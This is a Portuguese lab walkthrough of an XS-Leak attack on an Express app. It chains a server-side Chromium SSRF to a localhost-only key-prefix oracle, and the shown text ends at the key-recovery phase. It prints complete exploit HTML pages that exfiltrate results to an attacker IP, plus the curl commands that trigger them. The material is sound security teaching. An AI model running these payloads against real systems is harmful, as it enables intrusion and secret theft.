---
tags:
  - lab
  - offsec
  - xs-leak
  - ssrf
  - rce
alvo: 192.168.178.135
servico: HTTP Node.js/Express na porta 3000
cve: não aplicável
nivel: intermediário
status: concluído
data: 2026-07-14
---

# Walkthrough — XS-Leak e oráculo de prefixo em 192.168.178.135

## Como usar este documento

Este documento registra a investigação real e cronológica. Ele explica tanto o caminho bem-sucedido quanto as medições de tempo que não produziram um sinal confiável. Os comandos usam os valores reais do laboratório. O servidor gerou a chave aleatoriamente na inicialização; portanto, `7418270869` é a chave observada nesta execução e pode mudar após reinício.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`timing.html`, `timing-one.html`, `xs-oracle.html`).

## Índice

- [Como pensar](#como-pensar)
- [Conceitos antes dos comandos](#conceitos-antes-dos-comandos)
- [Pré-requisitos](#pré-requisitos)
- [Preparação — descobrir o IP usado para callbacks](#preparação--descobrir-o-ip-usado-para-callbacks)
- [Fase 1 — Descoberta de portas](#fase-1--descoberta-de-portas)
- [Fase 2 — Fingerprinting dos serviços](#fase-2--fingerprinting-dos-serviços)
- [Fase 3 — Leitura da aplicação e teste das restrições](#fase-3--leitura-da-aplicação-e-teste-das-restrições)
- [Fase 4 — Confirmação do navegador servidor](#fase-4--confirmação-do-navegador-servidor)
- [Fase 5 — Tentativa de oráculo por tempo](#fase-5--tentativa-de-oráculo-por-tempo)
- [Fase 6 — Oráculo XS-Leak por load e error](#fase-6--oráculo-xs-leak-por-load-e-error)
- [Fase 7 — Recuperação da chave](#fase-7--recuperação-da-chave)
- [Fase 8 — RCE e prova de root](#fase-8--rce-e-prova-de-root)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Troubleshooting](#troubleshooting)
- [Limpeza](#limpeza)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria obrigatória](#auditoria-obrigatória)

## Como pensar

```text
Portas TCP
   ↓
Express :3000 com /open-url, /search-key/:prefix e /run-cmd
   ↓
/search-key bloqueia o IP externo, mas aceita 127.0.0.1
   ↓
/open-url abre qualquer URL com Chromium no próprio servidor
   ↓
Página controlada pelo atacante carrega /search-key como subrecurso
   ↓
HTTP 200 gera load; HTTP 404 gera error
   ↓
Um dígito válido por rodada → chave numérica de 10 dígitos
   ↓
x-api-key correto em /run-cmd → execução de comandos como root
   ↓
/root/proof.txt (resultado antecipado no mapa; descoberta reproduzida na Fase 8)
```

O raciocínio central é separar **leitura** de **observação**. A SOP impede que a página atacante leia o corpo de uma resposta de outra origem. Ela não esconde todos os efeitos laterais. Eventos como `load` e `error` ainda permitem observar se um subrecurso carregou com sucesso. É parecido com não poder abrir uma carta, mas ainda conseguir observar se o carteiro a entregou ou devolveu.

## Conceitos antes dos comandos

### SSRF mediada por navegador

O endpoint `/open-url` não faz um `curl` simples: ele inicia Chromium por Puppeteer e visita uma URL escolhida pelo cliente. Como esse navegador roda no servidor, `127.0.0.1` aponta para o próprio alvo. A aplicação transforma uma entrada externa em acesso à rede local.

### SOP e XS-Leak

A Same-Origin Policy impede uma página de ler livremente dados de outra combinação de protocolo, host e porta. Um XS-Leak não quebra diretamente essa leitura; ele infere um segredo por efeitos observáveis, como tempo, cache, tamanho, redirecionamento ou evento de carregamento.

### Oráculo de prefixo

`/search-key/:prefix` devolve `200` quando a chave começa com o prefixo e `404` quando não começa. Isso é um oráculo: uma pergunta de sim/não. Como a chave contém apenas números, cada posição exige no máximo dez testes.

## Pré-requisitos

| Item | Valor usado | Finalidade |
|---|---|---|
| Alvo | `192.168.178.135` | Máquina autorizada do laboratório |
| Atacante/VPN | `192.168.45.240` | Hospedar a página XS-Leak |
| Nmap | `7.99` | Descoberta e fingerprinting de serviços |
| curl | versão instalada no host | Reproduzir requisições HTTP |
| Python | `3.13` | Servidor HTTP estático local |
| Chromium/Puppeteer | fornecido pelo alvo | Navegador que visita a página atacante |
| jq | versão instalada no host | Montar JSON seguro para comandos com espaços |
| iproute2 (`ip`) | versão instalada no host | Descobrir interfaces e a rota real até o alvo |
| Utilitários GNU (`ls`, `find`, `sed`, `tee`) | versões instaladas | Verificar artefatos, enumerar e preservar evidências |
| nano | opcional; alternativa didática não executada | Editor sugerido apenas para quem recriar os HTMLs manualmente |

## Preparação — descobrir o IP usado para callbacks

### Pensamento ofensivo

O HTML malicioso precisa devolver os resultados para uma máquina controlada pelo atacante. Não basta escolher qualquer endereço mostrado por `ip addr`: o endereço correto é o que o sistema operacional realmente usa para alcançar o alvo. Em uma máquina com Wi-Fi, VMware e VPN, várias interfaces coexistem. Por isso, primeiro listamos as interfaces e depois perguntamos ao kernel qual rota seria usada especificamente para `192.168.178.135`.

### O que fazer

**Objetivo:** identificar as interfaces locais e confirmar o endereço de origem da rota até o alvo.

```bash
ip -br addr
ip route get 192.168.178.135
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `ip` | Consulta configuração e roteamento de rede no Linux | Identifica o endereço que receberá callbacks |
| `-br` | Usa formato resumido, ou *brief* | Facilita comparar várias interfaces |
| `addr` | Mostra endereços atribuídos às interfaces | Revela Wi-Fi, redes virtuais e VPN |
| `route get` | Simula a decisão de roteamento para um destino | Confirma qual interface e IP de origem alcançam o alvo |
| `192.168.178.135` | Destino real consultado | Evita escolher uma interface que não possui rota para o laboratório |

### Saída obtida

> Saída truncada — a real é maior. Foram mantidas as linhas que determinaram a rota do laboratório.

```text
wlan0            UP             192.168.15.6/24
tun0             UNKNOWN        192.168.45.240/24
192.168.178.135 via 192.168.45.254 dev tun0 src 192.168.45.240 uid 0
    cache
```

### O que observar

`dev tun0` informa que o tráfego sai pela VPN. `src 192.168.45.240` é a evidência que justifica o IP colocado nos callbacks dos scripts. Em outro ambiente, o leitor deve usar o valor `src` obtido em sua própria rota, não copiar cegamente este endereço.

### Por quê / decisão

**Hipótese:** o endereço de callback deveria ser o IP da interface VPN, e não o Wi-Fi `192.168.15.6`.

**Resultado:** `ip route get` escolheu `tun0` e `src 192.168.45.240`.

**Decisão:** hospedar os HTMLs em `192.168.45.240:8080` e embutir esse IP nas URLs de exfiltração.

## Fase 1 — Descoberta de portas

### O que fazer

**Objetivo:** descobrir toda porta TCP aberta. O Nmap foi escolhido porque testa o espaço completo de portas e salva evidências em formatos reutilizáveis.

```bash
nmap -Pn -p- --min-rate 3000 -T4 192.168.178.135 -oA /root/lab-192.168.178.135/nmap-all
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `nmap` | Scanner de rede | Descobrir a superfície TCP |
| `-Pn` | Não depende de ping prévio | Evita falso negativo por ICMP filtrado |
| `-p-` | Testa as 65.535 portas TCP | O enunciado não informava a porta |
| `--min-rate 3000` | Solicita ao menos 3.000 pacotes por segundo | Acelera o laboratório local |
| `-T4` | Perfil de temporização rápido | Adequado à rede de laboratório |
| `192.168.178.135` | IP real do alvo | Mantém o comando pronto para copiar |
| `-oA caminho` | Salva nos formatos normal, XML e grepable | Preserva evidência exata |

### Saída obtida

```text
PORT     STATE SERVICE
22/tcp   open  ssh
631/tcp  open  ipp
3000/tcp open  ppp

Nmap done: 1 IP address (1 host up) scanned in 25.39 seconds
```

### O que observar

A porta `3000` recebeu uma identificação preliminar genérica (`ppp`). Isso ainda não prova o protocolo; a próxima fase precisa detectar versão e conteúdo.

### Por quê / decisão

**Hipótese:** a porta `3000` poderia ser o serviço HTTP mínimo descrito pelo laboratório.

**Resultado:** havia três portas abertas, e `3000` era a porta não padrão mais compatível com aplicações web de desenvolvimento.

**Decisão:** executar scripts NSE e detecção de versão somente nas portas descobertas.

## Fase 2 — Fingerprinting dos serviços

### O que fazer

**Objetivo:** confirmar protocolos, versões e títulos HTTP com Nmap.

```bash
nmap -Pn -sC -sV -p22,631,3000 192.168.178.135 -oA /root/lab-192.168.178.135/nmap-services
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | Executa scripts NSE padrão | Coleta títulos e chaves SSH sem exploração |
| `-sV` | Detecta produto e versão | Corrige a identificação preliminar da porta 3000 |
| `-p22,631,3000` | Limita às portas confirmadas | Evita repetir o scan completo |
| `-Pn` | Trata o host como ativo | Mantém consistência com a descoberta |
| `-oA` | Salva três formatos | Mantém a trilha de evidência |

### Saída obtida

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
631/tcp  open  ipp     CUPS 2.4
|_http-server-header: CUPS/2.4 IPP/2.1
|_http-title: Forbidden - CUPS v2.4.16
3000/tcp open  http    Node.js Express framework
|_http-title: Fetch your website
```

### O que observar

`3000/tcp` foi confirmado como Express e o título “Fetch your website” corresponde ao recurso de busca de URLs do enunciado. O CUPS externo devolvia `403` e não foi necessário para a cadeia.

### Por quê / decisão

**Hipótese:** o aplicativo vulnerável era o Express em `3000`.

**Resultado:** a detecção de serviço e o título confirmaram a hipótese.

**Decisão:** inspecionar a página raiz e o JavaScript entregue ao navegador.

## Fase 3 — Leitura da aplicação e teste das restrições

### O que fazer

**Objetivo:** usar curl para ver cabeçalhos, HTML e JavaScript sem interpretação do navegador.

```bash
curl -i --max-time 10 http://192.168.178.135:3000/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl` | Cliente HTTP de linha de comando | Mostra a resposta bruta |
| `-i` | Inclui cabeçalhos HTTP | Permite ver status, produto e tipo de conteúdo |
| `--max-time 10` | Limita a operação a dez segundos | Evita espera indefinida |
| URL | Define esquema, IP, porta e rota | Acessa diretamente a raiz observada |

### Saída obtida

> Saída truncada — a real é maior. Abaixo estão os trechos literais que revelaram a superfície.

```html
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: text/html; charset=utf-8

<input type="text" id="urlInput" placeholder="https://example.com">
<button onclick="openUrl()">Open URL</button>
<input type="text" id="cmdInput" placeholder="ls, whoami">
<input type="text" id="apiKeyInput" placeholder="API key">
<!-- Now API key is only numbers -->

await fetch('/open-url', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ url })
})

const res = await fetch('/run-cmd', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'x-api-key': key
  },
  body: JSON.stringify({ cmd })
})

const res = await fetch(`/search-key/${prefix}`)
```

### O que observar

O próprio cliente revelou as três rotas, seus métodos, os nomes `url` e `cmd`, o cabeçalho `x-api-key` e a pista de que a chave contém apenas números.

### Testes negativos reais

```bash
curl -i --max-time 15 http://192.168.178.135:3000/search-key/1
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Inclui o status | Diferencia bloqueio de prefixo inválido |
| `--max-time 15` | Limita a espera | Protege contra endpoint lento |
| `/search-key/1` | Envia o prefixo numérico `1` | Testa diretamente a restrição de localhost |

```text
HTTP/1.1 403 Forbidden
Content-Length: 9

Forbidden
```

```bash
curl -i --max-time 15 -X POST http://192.168.178.135:3000/run-cmd -H 'Content-Type: application/json' -H 'x-api-key: 1' --data '{"cmd":"id"}'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-X POST` | Força o método POST | É o método usado pelo JavaScript da página |
| `-H` | Adiciona um cabeçalho | Envia tipo JSON e uma chave de teste |
| `--data` | Envia o corpo literal | Coloca `id` no campo `cmd` |
| Aspas simples | Impedem interpretação do JSON pelo shell | Preservam chaves e aspas duplas |

```text
HTTP/1.1 401 Unauthorized
Content-Length: 12

Unauthorized
```

### Por quê / decisão

**Hipótese:** `/search-key` verificava a origem pelo IP e `/run-cmd` exigia igualdade exata da chave.

**Resultado:** o primeiro devolveu `403`; o segundo, `401` com chave inválida.

**Decisão:** fazer o servidor visitar seu próprio `127.0.0.1` por `/open-url`.

## Fase 4 — Confirmação do navegador servidor

### Pensamento ofensivo

**Observação:** o acesso externo a `/search-key/1` recebeu `403`, enquanto `/open-url` aceitava uma URL arbitrária. **Restrição:** nosso IP não é localhost. **Pergunta ofensiva:** se o próprio servidor abrir `http://127.0.0.1:3000/search-key/1`, qual IP o Express enxergará? **Hipótese:** Puppeteer originará a conexão pelo loopback e satisfará o filtro. O próximo POST foi escolhido para discriminar essa hipótese sem ainda tentar recuperar a chave.

### O que fazer

**Objetivo:** confirmar que `/open-url` consegue alcançar a rota bloqueada a partir do localhost.

```bash
curl -i --max-time 20 -X POST http://192.168.178.135:3000/open-url -H 'Content-Type: application/json' --data '{"url":"http://127.0.0.1:3000/search-key/1"}'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-X POST` | Usa POST | Corresponde à implementação cliente |
| `-H 'Content-Type: application/json'` | Declara JSON | O body parser do Express espera esse formato |
| `--data` | Envia a URL escolhida | Faz o navegador do alvo visitar seu localhost |
| `127.0.0.1` | Loopback visto pelo servidor | Contorna o filtro baseado somente em IP |

```text
HTTP/1.1 200 OK
Content-Length: 11

Page opened
```

### O que observar

A resposta não contém o conteúdo da URL visitada. Ela apenas confirma que a página foi aberta. Isso é um SSRF cego mediado por navegador: precisamos de um canal lateral para distinguir `200` de `404`.

## Fase 5 — Tentativa de oráculo por tempo

### Pensamento ofensivo

**Observação:** `/open-url` só devolvia `Page opened`; o corpo e o status internos não chegavam ao curl. **Restrição:** tratava-se de SSRF cego. **Pergunta ofensiva:** mesmo sem ler a resposta, o tempo externo muda entre prefixo válido e inválido? **Hipótese:** diferenças internas de processamento poderiam alterar `time_total`. O teste repetiu todos os dígitos para comparar distribuições, não apenas uma amostra isolada.

### O que fazer

**Objetivo:** calibrar se o tempo total externo de `/open-url` separava prefixo correto de incorreto.

```bash
for round in 1 2 3; do for d in 0 1 2 3 4 5 6 7 8 9; do curl -sS -o /dev/null --max-time 12 -w "round=$round prefix=$d code=%{http_code} time=%{time_total}\n" -X POST http://192.168.178.135:3000/open-url -H 'Content-Type: application/json' --data "{\"url\":\"http://127.0.0.1:3000/search-key/$d\"}"; done; done
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `for`, `do` e `done` | Iniciam, delimitam e encerram repetições | Testam três rodadas e dez dígitos |
| `;` | Separa comandos sequenciais | Estrutura os dois laços na mesma linha |
| `$round` e `$d` | Expansões das variáveis dos laços | Identificam rodada e candidato; são valores gerados no próprio comando |
| `-sS` | Silencia progresso, mas mantém erros | Produz tabela legível |
| `-o /dev/null` | Descarta o corpo | Só o tempo e status interessavam |
| `-w` | Imprime métricas do curl | Mede `time_total` e status HTTP |
| `\n` | Insere nova linha na saída formatada | Uma medição por linha |
| `\"` | Preserva aspas JSON dentro de string dupla | Permite expandir `$d` sem quebrar o JSON |

### Saída obtida

> Saída truncada — a real é maior; foram 30 medições. Este é um recorte literal representativo.

```text
round=1 prefix=0 code=200 time=1.031406
round=1 prefix=1 code=200 time=1.013327
round=1 prefix=6 code=200 time=1.219783
round=1 prefix=7 code=200 time=1.014727
round=2 prefix=7 code=200 time=1.150377
round=3 prefix=7 code=200 time=0.965797
round=3 prefix=9 code=200 time=1.011944
```

### O que observar

Todos os resultados externos eram `200` porque esse era o status de `/open-url`, não de `/search-key`. Os tempos se concentraram perto de um segundo e os outliers mudaram de candidato.

### Tentativa interna e falha prática

Uma página `timing.html` foi hospedada no atacante para usar `performance.now()` dentro do Chromium. O primeiro servidor tentou usar a porta 8000:

#### Artefato temporal completo

O arquivo foi criado no diretório `/root/lab-192.168.178.135/` pelo editor disponível no workspace. Para reprodução manual, abra um editor, salve exatamente o conteúdo abaixo como `timing.html` e mantenha o terminal do servidor HTTP no mesmo diretório.

> **Não executado nesta máquina — alternativa didática**

**Objetivo:** abrir um editor terminal para salvar manualmente o primeiro artefato temporal.

```bash
nano /root/lab-192.168.178.135/timing.html
```

| Elemento | O que faz | Por que seria usado aqui |
|---|---|---|
| `nano` | Abre um editor de texto no terminal | Permite criar manualmente o HTML mostrado abaixo |
| Caminho absoluto | Define exatamente onde salvar | O servidor Python será iniciado nesse diretório |

Conteúdo integral da versão usada:

```html
<!doctype html>
<meta charset="utf-8">
<script>
(async () => {
  const base = new URLSearchParams(location.search).get('p') || '';
  const samples = {};
  for (let round = 0; round < 3; round++) {
    for (let digit = 0; digit <= 9; digit++) {
      const start = performance.now();
      try {
        await fetch(`http://127.0.0.1:3000/search-key/${base}${digit}?r=${round}-${Math.random()}`, {
          mode: 'no-cors',
          cache: 'no-store'
        });
      } catch (error) {}
      (samples[digit] ||= []).push(performance.now() - start);
    }
  }
  const data = encodeURIComponent(JSON.stringify({base, samples}));
  navigator.sendBeacon(`http://192.168.45.240:8080/result?data=${data}`, 'done');
})();
</script>
```

O segundo artefato temporal, `timing-one.html`, isolou um candidato e coletou vinte amostras. Ele também foi efetivamente servido e executado:

```html
<!doctype html>
<meta charset="utf-8">
<script>
(async () => {
  const candidate = new URLSearchParams(location.search).get('c');
  new Image().src = `http://192.168.45.240:8080/start?c=${candidate}`;
  const samples = [];
  for (let round = 0; round < 20; round++) {
    const start = performance.now();
    try {
      await fetch(`http://127.0.0.1:3000/search-key/${candidate}?r=${Math.random()}`, {
        mode: 'no-cors',
        cache: 'no-store'
      });
    } catch (error) {}
    samples.push(performance.now() - start);
  }
  new Image().src = `http://192.168.45.240:8080/done?c=${candidate}&t=${encodeURIComponent(samples.join(','))}`;
})();
</script>
```

| Construção JavaScript | O que faz | O que estávamos tentando descobrir |
|---|---|---|
| `performance.now()` | Obtém relógio de alta resolução no navegador | Mede apenas a requisição local, sem o custo externo de iniciar Puppeteer |
| `mode: 'no-cors'` | Permite disparar a requisição sem ler o corpo | Respeita a SOP enquanto ainda observa duração |
| `cache: 'no-store'` | Evita reutilizar resposta em cache | Faz cada amostra chegar ao Express |
| `samples.push(valor)` | Armazena cada duração | Permite comparar várias medições em vez de um único outlier |
| `/start` e `/done` | Produzem callbacks no servidor atacante | Confirmam início, término, candidato e tempos |

#### Verificar os artefatos antes de servir

**Objetivo:** confirmar nomes, tamanhos e diretório dos três HTMLs que participaram da investigação.

```bash
ls -l /root/lab-192.168.178.135/*.html
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Lista arquivos em formato detalhado | Confirma que os artefatos existem e não estão vazios |
| `/root/lab-192.168.178.135/` | Diretório real de trabalho | É a raiz que será publicada pelo servidor HTTP |
| `*.html` | Curinga expandido pelo shell | Seleciona todos os HTMLs da exploração |

```text
-rw-rw-r-- 1 root root 665 Jul 14 17:16 /root/lab-192.168.178.135/timing-one.html
-rw-rw-r-- 1 root root 728 Jul 14 17:15 /root/lab-192.168.178.135/timing.html
-rw-rw-r-- 1 root root 741 Jul 14 17:17 /root/lab-192.168.178.135/xs-oracle.html
```

O `ls` acima foi executado durante a revisão documental, depois da exploração, apenas para verificar os artefatos preservados. Ele não altera o alvo nem os arquivos.

Antes de iniciar o servidor, o diretório de trabalho do terminal foi confirmado:

```bash
pwd
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `pwd` local | Mostra o diretório do shell atacante | Confirma qual pasta o servidor Python publicará |

```text
/root/lab-192.168.178.135
```

Este `pwd` é local, no atacante. Ele não é o `pwd` enviado posteriormente a `/run-cmd`.

**Objetivo:** iniciar um servidor HTTP estático na máquina atacante para entregar os HTMLs ao Chromium do alvo.

```bash
python3 -m http.server 8000 --bind 0.0.0.0
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 -m http.server` | Inicia servidor HTTP estático | Entrega a página ao navegador do alvo |
| `8000` | Escolhe a porta TCP | Primeira porta tentada |
| `--bind 0.0.0.0` | Escuta em todas as interfaces locais | Permite acesso pela VPN |

```text
OSError: [Errno 98] Address already in use
```

A porta já pertencia a outro processo. Sem interrompê-lo, o listener foi movido para 8080:

```bash
python3 -m http.server 8080 --bind 0.0.0.0
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `8080` | Usa uma segunda porta HTTP | Evita interferir no serviço já existente em 8000 |
| `--bind 0.0.0.0` | Expõe na interface VPN | O alvo alcança `192.168.45.240` |

Os três pontos no fim da linha seguinte fazem parte da saída literal do Python e não representam truncamento.

```text
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
```

Com o servidor ativo, a versão sequencial foi acionada pelo Puppeteer com o comando realmente executado:

```bash
curl -sS --max-time 15 -X POST http://192.168.178.135:3000/open-url -H 'Content-Type: application/json' --data '{"url":"http://192.168.45.240:8080/timing.html?v=3"}'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `/open-url` | Manda o alvo iniciar Chromium | Executa o HTML no contexto de rede do servidor |
| `192.168.45.240:8080` | Aponta para o servidor HTTP do atacante | Entrega o artefato pela rota VPN confirmada |
| `timing.html` | Seleciona a versão sequencial | Mede candidatos dentro do navegador |
| `?v=3` | Adiciona query string à URL do HTML | Evita reutilização acidental de uma navegação anterior |
| Demais opções do curl | Já explicadas nas fases anteriores | Repetem POST JSON com timeout e erros visíveis |

Para a versão de vinte amostras por candidato, foram testados `10` a `19`:

```bash
for d in 0 1 2 3 4 5 6 7 8 9; do curl -sS -o /dev/null --max-time 10 -X POST http://192.168.178.135:3000/open-url -H 'Content-Type: application/json' --data "{\"url\":\"http://192.168.45.240:8080/timing-one.html?c=1$d&v=2\"}"; done
```

| Elemento/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `for d in 0` até `9` | Percorre os dez sufixos numéricos | Forma candidatos de `10` a `19` |
| `c=1$d` | Concatena o prefixo literal `1` ao dígito da rodada | Testava a hipótese temporal inicial, depois demonstrada incorreta |
| `&v=2` | Acrescenta um segundo parâmetro à URL | Identifica a versão do artefato; o `&` está dentro da string JSON e não inicia background no shell |
| `\"` | Mantém aspas literais no JSON enquanto permite expandir `$d` | Produz corpo válido para cada candidato |
| `-o /dev/null` | Descarta `Page opened` | Mantém o terminal focado nos callbacks do servidor Python |
| `; done` | Encerra cada iteração e depois o laço | Dispara os dez candidatos em sequência |

O navegador devolveu medições internas, mas as medianas continuaram sobrepostas. Um resultado real foi:

```text
10: 5.3,3.9,2,2.3,2.1,2.7,1.9,5,2.2,1.4,1.7,1.4,1.9,1.9,1.7,2,1.9,1.9,1.7,1.5
17: 3.9,2.6,3.1,3.8,1.9,2.1,1.5,1.7,1.8,1.5,1.9,1.5,1.7,1.5,1.2,1.5,1.9,1.6,1.7,1.7
```

### Por quê / decisão

**Hipótese:** um prefixo válido teria latência distinguível.

**Resultado:** o ruído e a normalização de aproximadamente um segundo impediram classificação robusta; a primeira inferência temporal apontou incorretamente para `1`, enquanto o oráculo determinístico posterior revelou `7`.

**Decisão:** abandonar tempo puro e explorar a diferença de status por eventos de subrecurso, outro tipo de XS-Leak.

## Fase 6 — Oráculo XS-Leak por load e error

> **Nota sobre o objetivo do laboratório:** o enunciado sugeria recuperar a chave por temporização. Essa hipótese foi testada na Fase 5, mas não produziu separação confiável nesta execução. A cadeia foi concluída com outro XS-Leak: eventos determinísticos `load/error` causados pela diferença `200/404`. Portanto, a solução final é um XS-Leak por evento de carregamento, não um ataque temporal bem-sucedido.

### Pensamento ofensivo

O bloqueio da SOP dizia “você não pode ler a resposta”, mas não dizia “você não pode tentar carregá-la como recurso”. A pergunta ofensiva passou a ser: **qual elemento do navegador reage de maneira diferente a sucesso e erro HTTP?** Um `<script>` externo oferece exatamente dois sinais observáveis: `onload` quando o recurso recebe resposta carregável e `onerror` quando recebe erro HTTP. Assim, convertemos o `200/404` escondido em `load/error` visível para a página atacante.

### Script completo usado

O arquivo servido foi `/root/lab-192.168.178.135/xs-oracle.html`. Seu conteúdo integral:

O arquivo foi criado no editor do workspace. Para reprodução manual:

> **Não executado nesta máquina — alternativa didática**

**Objetivo:** abrir um editor terminal para salvar manualmente o oráculo XS-Leak.

```bash
nano /root/lab-192.168.178.135/xs-oracle.html
```

| Elemento | O que faz | Por que seria usado aqui |
|---|---|---|
| `nano` | Abre o editor no terminal | Permite colar o HTML integral |
| Caminho absoluto | Salva dentro da raiz publicada em 8080 | Faz a URL `/xs-oracle.html` resolver corretamente |

```html
<!doctype html>
<meta charset="utf-8">
<script>
(async () => {
  const base = new URLSearchParams(location.search).get('p') || '';
  const test = digit => new Promise(resolve => {
    const element = document.createElement('script');
    element.src = `http://127.0.0.1:3000/search-key/${base}${digit}?r=${Math.random()}`;
    element.onload = () => resolve({digit, event: 'load'});
    element.onerror = () => resolve({digit, event: 'error'});
    document.head.appendChild(element);
  });
  const results = await Promise.all(Array.from({length: 10}, (_, digit) => test(digit)));
  const encoded = encodeURIComponent(JSON.stringify({base, results}));
  new Image().src = `http://192.168.45.240:8080/oracle?data=${encoded}`;
})();
</script>
```

### Como o script funciona

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `URLSearchParams` | Lê o prefixo `p` da URL | Reutiliza a página em cada rodada |
| `document.createElement('script')` | Cria um subrecurso JavaScript | Scripts cross-origin expõem `load/error` sem liberar o corpo |
| `127.0.0.1:3000` | Acessa o Express local ao alvo | Satisfaz a checagem de IP |
| `Math.random()` | Evita cache entre tentativas | Garante consulta nova ao oráculo |
| `onload` | Marca resposta HTTP carregada | Identifica o prefixo que recebeu `200` |
| `onerror` | Marca falha do subrecurso | Identifica candidatos que receberam `404` |
| `Promise.all` | Testa dez dígitos em paralelo | Termina antes do Puppeteer fechar a página |
| `encodeURIComponent` | Escapa JSON para uma URL | Exfiltra resultado sem ler o corpo protegido |
| `new Image().src` | Gera GET ao listener atacante | O log HTTP recebe o resultado |

### O que fazer

**Objetivo:** pedir ao Puppeteer que abra a página controlada e execute os dez testes locais.

```bash
curl -sS --max-time 15 -X POST http://192.168.178.135:3000/open-url -H 'Content-Type: application/json' --data '{"url":"http://192.168.45.240:8080/xs-oracle.html?p="}'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Remove progresso e preserva erros | Mantém a resposta curta |
| `--max-time 15` | Limita a requisição | Puppeteer pode demorar para iniciar |
| `-X POST` | Seleciona POST | `/open-url` aceita POST |
| `-H` | Define JSON | Necessário ao body parser |
| `--data` | Envia a página atacante | `p=` inicia sem prefixo conhecido |

### Saída obtida

Resposta do aplicativo:

```text
Page opened
```

### Como ler o callback no terminal

O `new Image().src` não precisa receber uma página válida. Seu objetivo é obrigar Chromium a fazer um GET ao atacante. Por isso, o servidor Python respondeu `404`, mas registrou toda a query string. O `404` do listener não significa que o exploit falhou: a informação já chegou no caminho solicitado.

Callback bruto efetivamente registrado pelo servidor Python:

> Saída truncada — a linha real também continha IP, horário e versão HTTP. O parâmetro `data=` abaixo foi preservado integralmente.

```text
/oracle?data=%7B%22base%22%3A%22%22%2C%22results%22%3A%5B%7B%22digit%22%3A0%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A1%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A2%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A3%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A4%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A5%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A6%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A7%2C%22event%22%3A%22load%22%7D%2C%7B%22digit%22%3A8%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A9%2C%22event%22%3A%22error%22%7D%5D%7D
```

Sequências como `%7B` representam caracteres percent-encoded em URLs. Para transformar o valor de `data=` em JSON legível, foi executado:

**Objetivo:** decodificar localmente o callback sem modificar seu conteúdo.

```bash
python3 -c 'from urllib.parse import unquote; print(unquote("%7B%22base%22%3A%22%22%2C%22results%22%3A%5B%7B%22digit%22%3A0%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A1%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A2%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A3%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A4%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A5%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A6%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A7%2C%22event%22%3A%22load%22%7D%2C%7B%22digit%22%3A8%2C%22event%22%3A%22error%22%7D%2C%7B%22digit%22%3A9%2C%22event%22%3A%22error%22%7D%5D%7D"))'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 -c` | Executa o código Python fornecido na própria linha | Evita criar outro script apenas para decodificar |
| Aspas simples externas | Protegem o código contra interpretação do shell | Mantêm parênteses e espaços intactos |
| `from urllib.parse import unquote` | Importa o decodificador de percent-encoding | Converte `%7B`, `%22` e demais sequências |
| `print(valor)` | Escreve o resultado no terminal | Torna o JSON diretamente observável |
| Aspas duplas internas | Delimitam a string codificada dentro do Python | Não encerram as aspas simples do shell |

Saída decodificada obtida:

```json
{"base":"","results":[{"digit":0,"event":"error"},{"digit":1,"event":"error"},{"digit":2,"event":"error"},{"digit":3,"event":"error"},{"digit":4,"event":"error"},{"digit":5,"event":"error"},{"digit":6,"event":"error"},{"digit":7,"event":"load"},{"digit":8,"event":"error"},{"digit":9,"event":"error"}]}
```

### O que observar

Somente o dígito `7` produziu `load`. O corpo da resposta local nunca foi lido; apenas o evento de carregamento vazou o status útil.

## Fase 7 — Recuperação da chave

### Pensamento ofensivo

**Observação:** exatamente um candidato produz `load` para cada prefixo. **Pergunta ofensiva:** como transformar esse bit de informação em uma chave inteira e como saber quando parar? **Hipótese:** acrescentar o dígito vencedor produz um novo prefixo válido; somente `/run-cmd`, que compara igualdade, confirma a chave completa. Isso levou ao processo iterativo abaixo e ao teste explícito do prefixo de oito dígitos.

### O que fazer

